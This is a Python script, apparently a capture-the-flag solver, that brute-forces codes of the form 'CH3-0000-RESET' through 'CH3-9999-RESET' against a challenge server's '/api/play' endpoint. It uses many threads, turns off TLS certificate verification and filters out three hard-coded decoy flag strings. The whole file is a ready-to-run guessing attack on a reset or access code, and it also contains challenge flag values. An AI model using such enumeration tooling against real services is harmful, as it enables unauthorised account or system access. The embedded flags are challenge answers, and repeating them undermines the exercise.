import requests, urllib3, sys, time, itertools
from concurrent.futures import ThreadPoolExecutor, as_completed
urllib3.disable_warnings()
BASE=sys.argv[1] if len(sys.argv)>1 else "https://dead-air-5e8d7014d60f.136-85-90-197.sslip.io"
PAT=sys.argv[2] if len(sys.argv)>2 else "CH3-{}-RESET"
LO=int(sys.argv[3]) if len(sys.argv)>3 else 0
HI=int(sys.argv[4]) if len(sys.argv)>4 else 9999
WIDTH=int(sys.argv[5]) if len(sys.argv)>5 else 4
WORKERS=int(sys.argv[6]) if len(sys.argv)>6 else 24
DECOYS={"AICA{f4c70ry_d3f4ul75_0p3n_0nly_7h3_b4773ry_c0v3r}",
        "AICA{bl00p3r_r33l_574rr1ng_y0u_4nd_4_d3bu6_h34d3r}",
        "AICA{7h15_15_0nly_4_7357_c4rd_pl3453_574nd_by}"}
import threading
lock=threading.Lock()
found=[]; done=[0]; t0=time.time()
local=threading.local()
def sess():
    if not hasattr(local,"s"):
        local.s=requests.Session(); local.s.verify=False
    return local.s
def one(i):
    code=PAT.format(str(i).zfill(WIDTH))
    try:
        r=sess().post(BASE+"/api/play", json={"code":code}, timeout=10)
        j=r.json()
    except Exception as e:
        return None
    if j.get("signal") and j.get("tape") not in DECOYS:
        with lock:
            found.append((code,j))
            print("HIT",code,j,flush=True)
    with lock:
        done[0]+=1
        if done[0]%2000==0:
            el=time.time()-t0; print(f"  {done[0]} done {el:.1f}s {done[0]/el:.0f}/s",flush=True)
    return None
print(f"pattern={PAT!r} range={LO}..{HI} workers={WORKERS}",flush=True)
with ThreadPoolExecutor(max_workers=WORKERS) as ex:
    futs=[ex.submit(one,i) for i in range(LO,HI+1)]
    for f in as_completed(futs):
        f.result()
print("done",done[0],"elapsed",round(time.time()-t0,1),"found",found,flush=True)
